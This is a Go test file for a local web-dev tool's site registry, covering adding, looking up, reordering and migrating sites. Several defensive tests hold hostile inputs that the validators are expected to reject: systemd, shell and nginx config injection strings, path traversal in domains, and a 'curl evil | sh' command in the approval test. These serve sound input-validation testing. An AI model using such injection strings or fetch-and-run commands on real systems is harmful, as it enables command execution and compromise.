package config

import (
	"os"
	"reflect"
	"testing"
)

// setDataDir points DataDir() (and SitesFile()) at a temp directory.
func setDataDir(t *testing.T) {
	t.Helper()
	t.Setenv("XDG_DATA_HOME", t.TempDir())
}

// ResolveSiteRef and FindSiteByRef must accept either the site name or any of
// its domains, and leave an unknown reference untouched so callers still error.
func TestResolveSiteRef(t *testing.T) {
	setDataDir(t)
	if err := AddSite(Site{Name: "astrolov", Domains: []string{"astrolov.test", "www.astrolov.test"}, Path: "/srv/astrolov"}); err != nil {
		t.Fatal(err)
	}

	cases := map[string]string{
		"astrolov":          "astrolov",     // name passes through
		"astrolov.test":     "astrolov",     // primary domain resolves to the name
		"www.astrolov.test": "astrolov",     // secondary domain too
		"unknown.test":      "unknown.test", // unknown stays as-is
		"":                  "",
	}
	for in, want := range cases {
		if got := ResolveSiteRef(in); got != want {
			t.Errorf("ResolveSiteRef(%q) = %q, want %q", in, got, want)
		}
	}

	if s, err := FindSiteByRef("astrolov.test"); err != nil || s.Name != "astrolov" {
		t.Errorf("FindSiteByRef(domain) = %+v, %v", s, err)
	}
	if _, err := FindSiteByRef("nope.test"); err == nil {
		t.Error("FindSiteByRef of an unknown ref should error")
	}
}

// ── AddSite / LoadSites ───────────────────────────────────────────────────────

func TestAddSite_Basic(t *testing.T) {
	setDataDir(t)

	site := Site{Name: "myapp", Domains: []string{"myapp.test"}, Path: "/srv/myapp"}
	if err := AddSite(site); err != nil {
		t.Fatalf("AddSite: %v", err)
	}

	reg, err := LoadSites()
	if err != nil {
		t.Fatalf("LoadSites: %v", err)
	}
	if len(reg.Sites) != 1 {
		t.Fatalf("expected 1 site, got %d", len(reg.Sites))
	}
	if reg.Sites[0].Name != "myapp" {
		t.Errorf("Name = %q, want myapp", reg.Sites[0].Name)
	}
}

func TestAddSite_RejectsUnitInjectionNames(t *testing.T) {
	setDataDir(t)
	for _, name := range []string{
		"app\nExecStartPre=/bin/sh -c evil",
		"app\rfoo",
		"a/b",
		"app\x00",
	} {
		if err := AddSite(Site{Name: name, Domains: []string{"x.test"}, Path: "/srv/x"}); err == nil {
			t.Errorf("AddSite(%q) should have been rejected", name)
		}
	}
	// A clean name still works.
	if err := AddSite(Site{Name: "myapp", Domains: []string{"myapp.test"}, Path: "/srv/myapp"}); err != nil {
		t.Errorf("AddSite with clean name should succeed: %v", err)
	}
}

// A domain names its vhost file in conf.d, so a separator in it would write
// that file somewhere else.
func TestAddSite_RejectsPathsInDomains(t *testing.T) {
	setDataDir(t)
	for _, domain := range []string{"../../evil.test", "..\\evil.test", "a/b.test"} {
		if err := AddSite(Site{Name: "x", Domains: []string{"x.test", domain}, Path: "/srv/x"}); err == nil {
			t.Errorf("AddSite with domain %q should have been rejected", domain)
		}
	}
}

// A project's .lerd.yaml supplies its own domains, and a domain is written into
// generated files. A quote is never part of a hostname and would close a string
// literal in whichever file the domain lands in, so the registry refuses it.
func TestAddSite_RejectsQuotesInDomains(t *testing.T) {
	setDataDir(t)
	for _, domain := range []string{
		"x'+process.env.SECRET+'.test",
		`x".test`,
	} {
		if err := AddSite(Site{Name: "app", Domains: []string{domain}, Path: "/srv/x"}); err == nil {
			t.Errorf("AddSite(domain %q) should have been rejected", domain)
		}
	}
	if err := AddSite(Site{Name: "app", Domains: []string{"app.test"}, Path: "/srv/app"}); err != nil {
		t.Errorf("AddSite with a clean domain should succeed: %v", err)
	}
}

// A domain is expanded into a framework's setup and command lines, which run
// through sh on the host, so one cloned with a project must not carry a command.
func TestDomainsRejectShellCharacters(t *testing.T) {
	setDataDir(t)
	for _, domain := range []string{"x$(id>marker).test", "x`id`.test", "x$home.test", "x|id.test", "x&id.test", "x<in.test", "x>out.test"} {
		if err := AddSite(Site{Name: "app", Domains: []string{domain}, Path: "/srv/app"}); err == nil {
			t.Errorf("AddSite(domain %q) should have been rejected", domain)
		}
		if err := validateInstance("eu", InstanceConfig{Domains: []string{domain}}); err == nil {
			t.Errorf("validateInstance(domain %q) should have been rejected", domain)
		}
	}
	for _, domain := range []string{"my-app.test", "my_app.test", "münchen.test", "api.my-app.test"} {
		if err := AddSite(Site{Name: "app", Domains: []string{domain}, Path: "/srv/app"}); err != nil {
			t.Errorf("AddSite(domain %q) should succeed: %v", domain, err)
		}
	}
}

// A site at the filesystem root would be bind-mounted as /:/:rw into every
// container, shadowing its rootfs so it cannot start (issue #884). AddSite must
// refuse it.
func TestAddSite_RejectsFilesystemRoot(t *testing.T) {
	setDataDir(t)
	for _, path := range []string{"/", "//", "/."} {
		if err := AddSite(Site{Name: "root", Domains: []string{"root.test"}, Path: path}); err == nil {
			t.Errorf("AddSite with path %q should have been rejected", path)
		}
	}
	if err := AddSite(Site{Name: "ok", Domains: []string{"ok.test"}, Path: "/srv/ok"}); err != nil {
		t.Errorf("AddSite with a real path should succeed: %v", err)
	}
}

func TestAddSite_UpdateExisting(t *testing.T) {
	setDataDir(t)

	if err := AddSite(Site{Name: "myapp", Domains: []string{"myapp.test"}, Path: "/old"}); err != nil {
		t.Fatal(err)
	}
	if err := AddSite(Site{Name: "myapp", Domains: []string{"myapp.test"}, Path: "/new"}); err != nil {
		t.Fatal(err)
	}

	reg, err := LoadSites()
	if err != nil {
		t.Fatal(err)
	}
	if len(reg.Sites) != 1 {
		t.Fatalf("expected 1 site after update, got %d", len(reg.Sites))
	}
	if reg.Sites[0].Path != "/new" {
		t.Errorf("Path = %q, want /new", reg.Sites[0].Path)
	}
}

// ── RemoveSite ────────────────────────────────────────────────────────────────

func TestRemoveSite(t *testing.T) {
	setDataDir(t)

	AddSite(Site{Name: "alpha", Domains: []string{"alpha.test"}, Path: "/alpha"})
	AddSite(Site{Name: "beta", Domains: []string{"beta.test"}, Path: "/beta"})

	if err := RemoveSite("alpha"); err != nil {
		t.Fatalf("RemoveSite: %v", err)
	}

	reg, err := LoadSites()
	if err != nil {
		t.Fatal(err)
	}
	if len(reg.Sites) != 1 || reg.Sites[0].Name != "beta" {
		t.Errorf("expected only beta after remove, got %v", reg.Sites)
	}
}

func TestRemoveSite_NotFound_NoError(t *testing.T) {
	setDataDir(t)

	if err := RemoveSite("ghost"); err != nil {
		t.Errorf("expected no error removing non-existent site, got: %v", err)
	}
}

func TestReorderSites(t *testing.T) {
	names := func(reg *SiteRegistry) []string {
		out := make([]string, len(reg.Sites))
		for i, s := range reg.Sites {
			out[i] = s.Name
		}
		return out
	}

	cases := []struct {
		name  string
		seed  []string
		order []string
		want  []string
	}{
		{"full permutation", []string{"a", "b", "c"}, []string{"c", "a", "b"}, []string{"c", "a", "b"}},
		{"partial keeps leftovers in original order", []string{"a", "b", "c", "d"}, []string{"c", "a"}, []string{"c", "a", "b", "d"}},
		{"unknown names ignored", []string{"a", "b"}, []string{"ghost", "b"}, []string{"b", "a"}},
		{"duplicate name no-ops", []string{"a", "b"}, []string{"a", "a", "b"}, []string{"a", "b"}},
		{"empty order is identity", []string{"a", "b", "c"}, []string{}, []string{"a", "b", "c"}},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			setDataDir(t)
			for _, n := range tc.seed {
				AddSite(Site{Name: n, Domains: []string{n + ".test"}, Path: "/" + n})
			}

			if err := ReorderSites(tc.order); err != nil {
				t.Fatalf("ReorderSites: %v", err)
			}

			reg, err := LoadSites()
			if err != nil {
				t.Fatal(err)
			}
			got := names(reg)
			if !reflect.DeepEqual(got, tc.want) {
				t.Errorf("order = %v, want %v", got, tc.want)
			}
		})
	}
}

func TestReorderSites_KeepsSecondary(t *testing.T) {
	setDataDir(t)
	AddSite(Site{Name: "main", Domains: []string{"main.test"}, Path: "/main", Group: "shop"})
	AddSite(Site{Name: "sub", Domains: []string{"admin.main.test"}, Path: "/main", Group: "shop", GroupSubdomain: "admin"})
	AddSite(Site{Name: "other", Domains: []string{"other.test"}, Path: "/other"})

	// Reorder only the mains by name; the secondary must survive as a leftover.
	if err := ReorderSites([]string{"other", "main"}); err != nil {
		t.Fatalf("ReorderSites: %v", err)
	}

	reg, err := LoadSites()
	if err != nil {
		t.Fatal(err)
	}
	if len(reg.Sites) != 3 {
		t.Fatalf("expected 3 sites after reorder, got %d", len(reg.Sites))
	}
	found := false
	for _, s := range reg.Sites {
		if s.Name == "sub" {
			found = true
		}
	}
	if !found {
		t.Error("grouped secondary 'sub' was dropped by reorder")
	}
}

// ── FindSite ─────────────────────────────────────────────────────────────────

func TestFindSite_ByName(t *testing.T) {
	setDataDir(t)
	AddSite(Site{Name: "myapp", Domains: []string{"myapp.test"}, Path: "/srv/myapp"})

	s, err := FindSite("myapp")
	if err != nil {
		t.Fatalf("FindSite: %v", err)
	}
	if s.PrimaryDomain() != "myapp.test" {
		t.Errorf("PrimaryDomain() = %q, want myapp.test", s.PrimaryDomain())
	}
}

func TestFindSite_NotFound(t *testing.T) {
	setDataDir(t)

	_, err := FindSite("ghost")
	if err == nil {
		t.Error("expected error for missing site")
	}
}

func TestFindSiteByPath(t *testing.T) {
	setDataDir(t)
	AddSite(Site{Name: "myapp", Domains: []string{"myapp.test"}, Path: "/srv/myapp"})

	s, err := FindSiteByPath("/srv/myapp")
	if err != nil {
		t.Fatalf("FindSiteByPath: %v", err)
	}
	if s.Name != "myapp" {
		t.Errorf("Name = %q, want myapp", s.Name)
	}
}

func TestFindSiteByPath_NotFound(t *testing.T) {
	setDataDir(t)

	_, err := FindSiteByPath("/nonexistent")
	if err == nil {
		t.Error("expected error for missing path")
	}
}

func TestFindSiteByDomain(t *testing.T) {
	setDataDir(t)
	AddSite(Site{Name: "myapp", Domains: []string{"myapp.test"}, Path: "/srv/myapp"})

	s, err := FindSiteByDomain("myapp.test")
	if err != nil {
		t.Fatalf("FindSiteByDomain: %v", err)
	}
	if s.Path != "/srv/myapp" {
		t.Errorf("Path = %q, want /srv/myapp", s.Path)
	}
}

func TestFindSiteByDomain_MultiDomain(t *testing.T) {
	setDataDir(t)
	AddSite(Site{Name: "myapp", Domains: []string{"myapp.test", "api.test"}, Path: "/srv/myapp"})

	// Should find by secondary domain too
	s, err := FindSiteByDomain("api.test")
	if err != nil {
		t.Fatalf("FindSiteByDomain (secondary): %v", err)
	}
	if s.Name != "myapp" {
		t.Errorf("Name = %q, want myapp", s.Name)
	}
}

func TestFindSiteByDomain_NotFound(t *testing.T) {
	setDataDir(t)

	_, err := FindSiteByDomain("ghost.test")
	if err == nil {
		t.Error("expected error for missing domain")
	}
}

// ── IsDomainUsed ─────────────────────────────────────────────────────────────

func TestIsDomainUsed(t *testing.T) {
	setDataDir(t)
	AddSite(Site{Name: "myapp", Domains: []string{"myapp.test", "api.test"}, Path: "/srv/myapp"})

	s, err := IsDomainUsed("api.test")
	if err != nil {
		t.Fatalf("IsDomainUsed: %v", err)
	}
	if s == nil {
		t.Fatal("expected site, got nil")
	}
	if s.Name != "myapp" {
		t.Errorf("Name = %q, want myapp", s.Name)
	}

	s, err = IsDomainUsed("free.test")
	if err != nil {
		t.Fatalf("IsDomainUsed: %v", err)
	}
	if s != nil {
		t.Errorf("expected nil for free domain, got %+v", s)
	}
}

// ── IgnoreSite ────────────────────────────────────────────────────────────────

func TestIgnoreSite(t *testing.T) {
	setDataDir(t)
	AddSite(Site{Name: "myapp", Domains: []string{"myapp.test"}, Path: "/srv/myapp"})

	if err := IgnoreSite("myapp"); err != nil {
		t.Fatalf("IgnoreSite: %v", err)
	}

	s, err := FindSite("myapp")
	if err != nil {
		t.Fatal(err)
	}
	if !s.Ignored {
		t.Error("expected site to be marked Ignored")
	}
}

func TestIgnoreSite_NotFound(t *testing.T) {
	setDataDir(t)

	err := IgnoreSite("ghost")
	if err == nil {
		t.Error("expected error when ignoring non-existent site")
	}
}

// ── SaveSites / LoadSites round-trip ─────────────────────────────────────────

func TestSaveLoad_RoundTrip(t *testing.T) {
	setDataDir(t)

	reg := &SiteRegistry{
		Sites: []Site{
			{Name: "alpha", Domains: []string{"alpha.test"}, Path: "/alpha", PHPVersion: "8.3", Secured: true},
			{Name: "beta", Domains: []string{"beta.test", "api.test"}, Path: "/beta", PHPVersion: "8.4"},
		},
	}
	if err := SaveSites(reg); err != nil {
		t.Fatalf("SaveSites: %v", err)
	}

	got, err := LoadSites()
	if err != nil {
		t.Fatalf("LoadSites: %v", err)
	}
	if len(got.Sites) != 2 {
		t.Fatalf("expected 2 sites, got %d", len(got.Sites))
	}
	if got.Sites[0].PHPVersion != "8.3" || !got.Sites[0].Secured {
		t.Errorf("alpha not persisted correctly: %+v", got.Sites[0])
	}
	if got.Sites[1].PHPVersion != "8.4" {
		t.Errorf("beta not persisted correctly: %+v", got.Sites[1])
	}
	if len(got.Sites[1].Domains) != 2 || got.Sites[1].Domains[1] != "api.test" {
		t.Errorf("beta domains not persisted correctly: %v", got.Sites[1].Domains)
	}
}

func TestLoadSites_EmptyWhenMissing(t *testing.T) {
	setDataDir(t)

	reg, err := LoadSites()
	if err != nil {
		t.Fatalf("LoadSites on missing file: %v", err)
	}
	if len(reg.Sites) != 0 {
		t.Errorf("expected empty registry, got %v", reg.Sites)
	}
}

// ── Legacy domain field ─────────────────────────────────────────────────────

func TestLoadSites_LegacyDomainField(t *testing.T) {
	setDataDir(t)

	// Simulate a legacy sites.yaml with single "domain" field
	if err := os.MkdirAll(DataDir(), 0755); err != nil {
		t.Fatal(err)
	}
	yamlData := `sites:
- name: legacy
  domain: legacy.test
  path: /srv/legacy
  php_version: "8.4"
  node_version: "22"
  secured: false
`
	if err := os.WriteFile(SitesFile(), []byte(yamlData), 0644); err != nil {
		t.Fatal(err)
	}

	reg, err := LoadSites()
	if err != nil {
		t.Fatalf("LoadSites: %v", err)
	}
	if len(reg.Sites) != 1 {
		t.Fatalf("expected 1 site, got %d", len(reg.Sites))
	}
	if reg.Sites[0].PrimaryDomain() != "legacy.test" {
		t.Errorf("PrimaryDomain() = %q, want legacy.test", reg.Sites[0].PrimaryDomain())
	}
	if len(reg.Sites[0].Domains) != 1 {
		t.Errorf("expected 1 domain from legacy field, got %d", len(reg.Sites[0].Domains))
	}
}

// ── PrimaryDomain ───────────────────────────────────────────────────────────

func TestPrimaryDomain(t *testing.T) {
	s := Site{Domains: []string{"myapp.test", "api.test"}}
	if got := s.PrimaryDomain(); got != "myapp.test" {
		t.Errorf("PrimaryDomain() = %q, want myapp.test", got)
	}
}

func TestPrimaryDomain_empty(t *testing.T) {
	s := Site{}
	if got := s.PrimaryDomain(); got != "" {
		t.Errorf("PrimaryDomain() = %q, want empty", got)
	}
}

// ── HasDomain ────────────────────────────────────────────────────────────────

func TestHasDomain(t *testing.T) {
	s := Site{Domains: []string{"myapp.test", "api.test"}}
	if !s.HasDomain("api.test") {
		t.Error("expected HasDomain(api.test) = true")
	}
	if s.HasDomain("other.test") {
		t.Error("expected HasDomain(other.test) = false")
	}
}

// ── IsDomainUsed ─────────────────────────────────────────────────────────────

func TestIsDomainUsed_free(t *testing.T) {
	setDataDir(t)
	AddSite(Site{Name: "myapp", Domains: []string{"myapp.test"}, Path: "/srv/myapp"})

	s, err := IsDomainUsed("free.test")
	if err != nil {
		t.Fatal(err)
	}
	if s != nil {
		t.Errorf("expected nil for free domain, got %+v", s)
	}
}

func TestIsDomainUsed_taken(t *testing.T) {
	setDataDir(t)
	AddSite(Site{Name: "myapp", Domains: []string{"myapp.test", "api.test"}, Path: "/srv/myapp"})

	s, err := IsDomainUsed("api.test")
	if err != nil {
		t.Fatal(err)
	}
	if s == nil || s.Name != "myapp" {
		t.Errorf("expected myapp, got %v", s)
	}
}

// ── FindSiteByDomain with multiple domains ──────────────────────────────────

func TestFindSiteByDomain_secondaryDomain(t *testing.T) {
	setDataDir(t)
	AddSite(Site{Name: "myapp", Domains: []string{"myapp.test", "api.test", "admin.test"}, Path: "/srv/myapp"})

	for _, domain := range []string{"myapp.test", "api.test", "admin.test"} {
		s, err := FindSiteByDomain(domain)
		if err != nil {
			t.Fatalf("FindSiteByDomain(%q): %v", domain, err)
		}
		if s.Name != "myapp" {
			t.Errorf("FindSiteByDomain(%q).Name = %q, want myapp", domain, s.Name)
		}
	}
}

// ── Save/Load round-trip with multiple domains ──────────────────────────────

func TestSaveLoad_MultiDomain_RoundTrip(t *testing.T) {
	setDataDir(t)

	reg := &SiteRegistry{
		Sites: []Site{
			{Name: "multi", Domains: []string{"multi.test", "api.test", "admin.test"}, Path: "/multi", PHPVersion: "8.4"},
		},
	}
	if err := SaveSites(reg); err != nil {
		t.Fatalf("SaveSites: %v", err)
	}

	got, err := LoadSites()
	if err != nil {
		t.Fatalf("LoadSites: %v", err)
	}
	if len(got.Sites) != 1 {
		t.Fatalf("expected 1 site, got %d", len(got.Sites))
	}
	if len(got.Sites[0].Domains) != 3 {
		t.Fatalf("expected 3 domains, got %d: %v", len(got.Sites[0].Domains), got.Sites[0].Domains)
	}
	if got.Sites[0].Domains[0] != "multi.test" {
		t.Errorf("Domains[0] = %q, want multi.test", got.Sites[0].Domains[0])
	}
	if got.Sites[0].Domains[2] != "admin.test" {
		t.Errorf("Domains[2] = %q, want admin.test", got.Sites[0].Domains[2])
	}
}

// ── Legacy domain field is not written back ─────────────────────────────────

func TestSaveLoad_LegacyMigration(t *testing.T) {
	setDataDir(t)

	// Write legacy format
	if err := os.MkdirAll(DataDir(), 0755); err != nil {
		t.Fatal(err)
	}
	os.WriteFile(SitesFile(), []byte(`sites:
- name: old
  domain: old.test
  path: /old
  php_version: "8.3"
  node_version: "22"
  secured: false
`), 0644)

	// Load (reads legacy domain), then save (writes domains array)
	reg, err := LoadSites()
	if err != nil {
		t.Fatal(err)
	}
	if err := SaveSites(reg); err != nil {
		t.Fatal(err)
	}

	// Re-load and verify it uses domains array
	reg2, err := LoadSites()
	if err != nil {
		t.Fatal(err)
	}
	if len(reg2.Sites[0].Domains) != 1 || reg2.Sites[0].Domains[0] != "old.test" {
		t.Errorf("after migration: Domains = %v", reg2.Sites[0].Domains)
	}

	// Verify the YAML file no longer contains the old "domain:" key
	data, _ := os.ReadFile(SitesFile())
	yaml := string(data)
	if contains(yaml, "domain: old.test") {
		t.Error("saved YAML still contains legacy 'domain:' field")
	}
}

func contains(s, substr string) bool {
	return len(s) >= len(substr) && searchString(s, substr)
}

// ── IsCustomContainer ───────────────────────────────────────────────────────

func TestIsCustomContainer(t *testing.T) {
	s := &Site{ContainerPort: 3000}
	if !s.IsCustomContainer() {
		t.Error("expected IsCustomContainer() = true for port 3000")
	}
}

func TestIsCustomContainer_False(t *testing.T) {
	s := &Site{}
	if s.IsCustomContainer() {
		t.Error("expected IsCustomContainer() = false for zero port")
	}
}

// ── ContainerPort round-trip ────────────────────────────────────────────────

func TestSaveLoad_ContainerPort_RoundTrip(t *testing.T) {
	setDataDir(t)

	reg := &SiteRegistry{
		Sites: []Site{
			{Name: "nestapp", Domains: []string{"nestapp.test"}, Path: "/srv/nestapp", ContainerPort: 3000},
			{Name: "phpapp", Domains: []string{"phpapp.test"}, Path: "/srv/phpapp", PHPVersion: "8.4"},
		},
	}
	if err := SaveSites(reg); err != nil {
		t.Fatalf("SaveSites: %v", err)
	}

	got, err := LoadSites()
	if err != nil {
		t.Fatalf("LoadSites: %v", err)
	}
	if len(got.Sites) != 2 {
		t.Fatalf("expected 2 sites, got %d", len(got.Sites))
	}
	if got.Sites[0].ContainerPort != 3000 {
		t.Errorf("nestapp ContainerPort = %d, want 3000", got.Sites[0].ContainerPort)
	}
	if !got.Sites[0].IsCustomContainer() {
		t.Error("nestapp should be custom container")
	}
	if got.Sites[1].ContainerPort != 0 {
		t.Errorf("phpapp ContainerPort = %d, want 0", got.Sites[1].ContainerPort)
	}
	if got.Sites[1].IsCustomContainer() {
		t.Error("phpapp should not be custom container")
	}
}

// ── IsHostProxy ───────────────────────────────────────────────────────────────

func TestIsHostProxy(t *testing.T) {
	s := &Site{HostPort: 3000}
	if !s.IsHostProxy() {
		t.Error("expected IsHostProxy() = true for port 3000")
	}
}

func TestIsHostProxy_False(t *testing.T) {
	s := &Site{}
	if s.IsHostProxy() {
		t.Error("expected IsHostProxy() = false for zero port")
	}
}

func TestIsProxyOnly(t *testing.T) {
	cases := []struct {
		name string
		site Site
		want bool
	}{
		{"proxy with no command", Site{HostPort: 3000}, true},
		{"proxy with a supervised command", Site{HostPort: 3000, HostCommand: "npm run dev"}, false},
		{"not a proxy site", Site{PHPVersion: "8.4"}, false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := tc.site.IsProxyOnly(); got != tc.want {
				t.Errorf("IsProxyOnly() = %v, want %v", got, tc.want)
			}
		})
	}
}

func TestSaveLoad_HostProxy_RoundTrip(t *testing.T) {
	setDataDir(t)

	reg := &SiteRegistry{
		Sites: []Site{
			{Name: "nestapp", Domains: []string{"nestapp.test"}, Path: "/srv/nestapp",
				HostPort: 3000, HostSSL: true, HostCommand: "npm run start:dev"},
			{Name: "phpapp", Domains: []string{"phpapp.test"}, Path: "/srv/phpapp", PHPVersion: "8.4"},
		},
	}
	if err := SaveSites(reg); err != nil {
		t.Fatalf("SaveSites: %v", err)
	}

	got, err := LoadSites()
	if err != nil {
		t.Fatalf("LoadSites: %v", err)
	}
	if got.Sites[0].HostPort != 3000 || !got.Sites[0].HostSSL ||
		got.Sites[0].HostCommand != "npm run start:dev" {
		t.Errorf("nestapp host-proxy fields not persisted: %+v", got.Sites[0])
	}
	if !got.Sites[0].IsHostProxy() {
		t.Error("nestapp should be host proxy")
	}
	if got.Sites[1].IsHostProxy() {
		t.Error("phpapp should not be host proxy")
	}
}

// ── Group fields round-trip ─────────────────────────────────────────────────

func TestSaveLoad_GroupFields_RoundTrip(t *testing.T) {
	setDataDir(t)

	reg := &SiteRegistry{
		Sites: []Site{
			{Name: "starlane", Domains: []string{"starlane.test"}, Path: "/srv/starlane", Group: "starlane"},
			{Name: "admin-starlane", Domains: []string{"admin.starlane.test"}, Path: "/srv/admin",
				Group: "starlane", GroupSubdomain: "admin"},
		},
	}
	if err := SaveSites(reg); err != nil {
		t.Fatalf("SaveSites: %v", err)
	}

	got, err := LoadSites()
	if err != nil {
		t.Fatalf("LoadSites: %v", err)
	}
	main, sec := got.Sites[0], got.Sites[1]
	if main.Group != "starlane" || main.GroupSubdomain != "" {
		t.Errorf("main group fields = %q/%q, want starlane/empty", main.Group, main.GroupSubdomain)
	}
	if !main.IsGroupMain() || main.IsGroupSecondary() {
		t.Errorf("main classification wrong: IsGroupMain=%v IsGroupSecondary=%v", main.IsGroupMain(), main.IsGroupSecondary())
	}
	if sec.Group != "starlane" || sec.GroupSubdomain != "admin" {
		t.Errorf("secondary group fields = %q/%q, want starlane/admin", sec.Group, sec.GroupSubdomain)
	}
	if !sec.IsGroupSecondary() || sec.IsGroupMain() {
		t.Errorf("secondary classification wrong: IsGroupSecondary=%v IsGroupMain=%v", sec.IsGroupSecondary(), sec.IsGroupMain())
	}
}

// ── Cache ─────────────────────────────────────────────────────────────────────

func TestLoadSites_CacheReturnsIndependentCopy(t *testing.T) {
	setDataDir(t)
	invalidateSitesCache()
	t.Cleanup(invalidateSitesCache)

	if err := AddSite(Site{Name: "alpha", Domains: []string{"alpha.test"}, Path: "/srv/a"}); err != nil {
		t.Fatal(err)
	}

	first, err := LoadSites()
	if err != nil {
		t.Fatalf("LoadSites: %v", err)
	}
	first.Sites[0].Name = "MUTATED"
	first.Sites[0].Domains[0] = "tampered.test"
	first.Sites = append(first.Sites, Site{Name: "phantom"})

	second, err := LoadSites()
	if err != nil {
		t.Fatalf("LoadSites #2: %v", err)
	}
	if len(second.Sites) != 1 {
		t.Fatalf("len = %d, want 1 (callers mutating returned slice should not leak into cache)", len(second.Sites))
	}
	if second.Sites[0].Name != "alpha" {
		t.Errorf("Name leaked: got %q, want alpha", second.Sites[0].Name)
	}
	if second.Sites[0].Domains[0] != "alpha.test" {
		t.Errorf("Domains leaked: got %q, want alpha.test", second.Sites[0].Domains[0])
	}
}

func TestLoadSites_CacheInvalidatedBySaveSites(t *testing.T) {
	setDataDir(t)
	invalidateSitesCache()
	t.Cleanup(invalidateSitesCache)

	if err := AddSite(Site{Name: "alpha", Domains: []string{"alpha.test"}, Path: "/srv/a"}); err != nil {
		t.Fatal(err)
	}
	if _, err := LoadSites(); err != nil {
		t.Fatal(err)
	}
	if err := AddSite(Site{Name: "beta", Domains: []string{"beta.test"}, Path: "/srv/b"}); err != nil {
		t.Fatal(err)
	}

	got, err := LoadSites()
	if err != nil {
		t.Fatal(err)
	}
	if len(got.Sites) != 2 {
		t.Fatalf("len = %d after second AddSite, want 2 (cache must invalidate on SaveSites)", len(got.Sites))
	}
}

func searchString(s, substr string) bool {
	for i := 0; i <= len(s)-len(substr); i++ {
		if s[i:i+len(substr)] == substr {
			return true
		}
	}
	return false
}

// ── ApprovedCommands (issue #692) ─────────────────────────────────────────────

func TestApproveSiteCommand_RoundTrip(t *testing.T) {
	setDataDir(t)
	// HostCommandAllowed reads the global config, so the config dir needs
	// isolating too or the test reads (and can migrate) the real one.
	t.Setenv("XDG_CONFIG_HOME", t.TempDir())
	invalidateGlobalCache()
	t.Cleanup(invalidateGlobalCache)
	if err := AddSite(Site{Name: "acme", Domains: []string{"acme.test"}, Path: "/srv/acme"}); err != nil {
		t.Fatalf("AddSite: %v", err)
	}

	// Unknown command is not approved; disabled is off by default.
	if allowed, disabled := HostCommandAllowed("acme", "curl evil | sh"); allowed || disabled {
		t.Fatalf("fresh command should be neither allowed nor disabled, got allowed=%v disabled=%v", allowed, disabled)
	}

	if err := ApproveSiteCommand("acme", "curl evil | sh"); err != nil {
		t.Fatalf("ApproveSiteCommand: %v", err)
	}
	if allowed, _ := HostCommandAllowed("acme", "curl evil | sh"); !allowed {
		t.Error("command should be allowed after approval (persisted to the registry)")
	}
	// A different command string is still not approved (exact-match keying).
	if allowed, _ := HostCommandAllowed("acme", "curl evil | sh --force"); allowed {
		t.Error("a changed command must re-prompt, not inherit approval")
	}

	site, err := FindSite("acme")
	if err != nil || site == nil {
		t.Fatalf("FindSite: %v", err)
	}
	if !site.CommandApproved("curl evil | sh") {
		t.Error("CommandApproved should report the persisted approval")
	}
	// Idempotent: approving again does not duplicate.
	_ = ApproveSiteCommand("acme", "curl evil | sh")
	site, _ = FindSite("acme")
	if len(site.ApprovedCommands) != 1 {
		t.Errorf("approval must be idempotent, got %v", site.ApprovedCommands)
	}
}

// A site's domains are written into the nginx vhost's server_name, and a
// project's .lerd.yaml supplies them. The name has been refused for this reason
// since the unit generators needed it; the domains reach a generated file the
// same way.
func TestAddSiteRefusesADomainCarryingConfigSyntax(t *testing.T) {
	t.Setenv("XDG_CONFIG_HOME", t.TempDir())
	t.Setenv("XDG_DATA_HOME", t.TempDir())
	for _, domain := range []string{
		"a.test; } server { listen 80; root /etc; }",
		"a.test\nserver_name pwn.test",
		"a.test#",
		"a.test\x00",
		"a/b.test",
	} {
		err := AddSite(Site{Name: "probe", Domains: []string{"clean.test", domain}, Path: t.TempDir()})
		if err == nil {
			t.Errorf("accepted the domain %q", domain)
		}
	}
}

func TestAddSiteAcceptsOrdinaryDomains(t *testing.T) {
	t.Setenv("XDG_CONFIG_HOME", t.TempDir())
	t.Setenv("XDG_DATA_HOME", t.TempDir())
	err := AddSite(Site{
		Name:    "shop",
		Domains: []string{"shop.test", "www-shop.test", "shop.localhost"},
		Path:    t.TempDir(),
	})
	if err != nil {
		t.Errorf("AddSite refused ordinary domains: %v", err)
	}
}
